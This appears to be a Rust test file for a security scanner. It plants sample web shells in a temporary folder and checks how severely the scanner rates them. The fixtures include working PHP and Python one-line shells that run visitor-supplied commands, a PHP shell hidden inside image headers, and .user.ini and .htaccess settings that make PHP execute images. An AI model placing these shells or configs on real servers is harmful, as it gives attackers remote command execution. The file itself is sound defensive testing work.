//! Web shells found by following what a visitor sends through the file to where it is run, and
//! the PHP settings files that make PHP run images or text. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Services], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn found(report: &Report, rule: &str) -> Vec<(Severity, String)> {
    report.findings.iter().filter(|f| f.rule == rule).map(|f| (f.severity, f.evidence.clone())).collect()
}

/// The level of the web shell finding of one file holding `code`, named `name`.
fn level(name: &str, code: &str) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), &format!("/var/www/html/{name}"), code);
    found(&scan(dir.path()), "SVC-WEBSHELL").into_iter().map(|(s, _)| s).max()
}

#[test]
fn each_row_of_visitor_text_that_is_run() {
    for (name, code, want) in [
        ("a.php", "<?php $c = $_GET['c'];\nsystem($c);\n", Severity::High),
        ("b.php", "<?php\n$code = $_POST['code'];\neval($code);\n", Severity::High),
        ("c.php", "<?php system(trim($_GET['c'])); ?>", Severity::Critical),
        ("d.php", "<?php eval($_SERVER[\"HTTP_X\"]);", Severity::Critical),
        ("e.php", "<?php eval(file_get_contents(\"php://input\"));", Severity::Critical),
        ("f.php", "<?php array_map(\"assert\", array($_POST[\"x\"]));", Severity::Critical),
        ("g.php8", "<?php $x = $_REQUEST['x']; passthru($x);", Severity::High),
        ("h.pht", "<?php $x = base64_decode($_COOKIE['x']); echo `$x`;", Severity::High),
        ("i.phps", "<?php function run($c) { return shell_exec($c); } echo run($_GET['c']);", Severity::High),
        ("j.cgi", "#!/usr/bin/python3\nimport cgi, os\nform = cgi.FieldStorage()\nos.system(form.getvalue('c'))\n", Severity::Critical),
        ("k.py", "import cgi, subprocess\nform = cgi.FieldStorage()\ncmd = form.getfirst('cmd')\nprint(subprocess.check_output(cmd, shell=True))\n", Severity::High),
    ] {
        assert_eq!(level(name, code), Some(want), "{name}: {code}");
    }
}

#[test]
fn cleaned_values_and_ordinary_pages_stay_quiet() {
    for (name, code) in [
        ("a.php", "<?php system('ls ' . escapeshellarg($_GET['d']));"),
        ("b.php", "<?php exec('kill ' . escapeshellcmd($_GET['p']));"),
        ("c.php", "<?php passthru('ping -c1 ' . (int) $_GET['n']);"),
        ("d.php", "<?php $pdo->exec('DELETE FROM t WHERE id=' . intval($_GET['id']));"),
        ("e.php", "<?php $page = basename($_GET['p']); include __DIR__ . '/pages/default.php';"),
        ("f.php", "<?php $q = $_GET['q']; echo htmlspecialchars($q); // then exec($q) in a later version"),
        ("g.py", "import os\nos.system('uptime')\n"),
        ("h.php", "<?php if (isset($_GET['lang'])) { require 'lang/en.php'; }"),
    ] {
        assert_eq!(level(name, code), None, "{name}: {code}");
    }
}

#[test]
fn a_user_ini_that_adds_an_image_with_php_to_every_page_is_critical() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/www/html/.user.ini", "auto_prepend_file = uploads/logo.png\n");
    write(root, "/var/www/html/uploads/logo.png", "\u{89}PNG\r\n<?php eval($_POST['x']); ?>");
    write(root, "/var/www/html/index.php", "<?php echo 'hello';");
    let report = scan(root);
    let settings = found(&report, "SVC-PHP-SETTING");
    assert_eq!(settings.len(), 1, "{settings:?}");
    assert_eq!(settings[0].0, Severity::Critical);
    let shells = found(&report, "SVC-WEBSHELL");
    assert!(shells.iter().any(|(s, e)| *s == Severity::Critical && e.contains("logo.png")), "{shells:?}");
}

#[test]
fn an_htaccess_that_runs_images_as_php_is_reported_and_its_images_read() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/www/html/up/.htaccess", "AddType application/x-httpd-php .jpg\n");
    write(root, "/var/www/html/up/cat.jpg", "\u{ff}\u{d8}\u{ff}<?php $c=$_GET['c']; system($c); ?>");
    write(root, "/var/www/html/up/dog.jpg", "\u{ff}\u{d8}\u{ff}plain picture");
    let report = scan(root);
    let settings = found(&report, "SVC-PHP-SETTING");
    assert_eq!(settings.iter().map(|(s, _)| *s).collect::<Vec<_>>(), [Severity::Critical], "{settings:?}");
    assert!(found(&report, "SVC-WEBSHELL").iter().any(|(_, e)| e.contains("cat.jpg")));
    // without PHP in its pictures, the setting alone is High
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/var/www/html/up/.htaccess",
        "<FilesMatch \"\\.(gif)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>\n",
    );
    write(dir.path(), "/var/www/html/up/a.gif", "GIF89a");
    assert_eq!(
        found(&scan(dir.path()), "SVC-PHP-SETTING").iter().map(|(s, _)| *s).collect::<Vec<_>>(),
        [Severity::High]
    );
}

#[test]
fn ordinary_settings_files_stay_quiet() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // WordPress's rewrite rules, Wordfence's firewall added to every page, PHP-FPM for .php files
    write(root, "/var/www/html/.htaccess", "# BEGIN WordPress\n<IfModule mod_rewrite.c>\nRewriteEngine On\nRewriteRule ^index\\.php$ - [L]\n</IfModule>\n# END WordPress\n");
    write(
        root,
        "/var/www/html/.user.ini",
        "; Wordfence WAF\nauto_prepend_file = '/var/www/html/wordfence-waf.php'\nmemory_limit = 256M\n",
    );
    write(root, "/var/www/html/wordfence-waf.php", "<?php if (file_exists(__DIR__ . '/wp-content/plugins/wordfence/waf/bootstrap.php')) { include_once __DIR__ . '/wp-content/plugins/wordfence/waf/bootstrap.php'; }");
    write(root, "/var/www/app/.htaccess", "<FilesMatch \".+\\.ph(ar|p|tml)$\">\n    SetHandler \"proxy:unix:/run/php/php8.2-fpm.sock|fcgi://localhost\"\n</FilesMatch>\nphp_value upload_max_filesize 64M\n");
    let report = scan(root);
    assert!(found(&report, "SVC-PHP-SETTING").is_empty());
    assert!(found(&report, "SVC-WEBSHELL").is_empty());
}
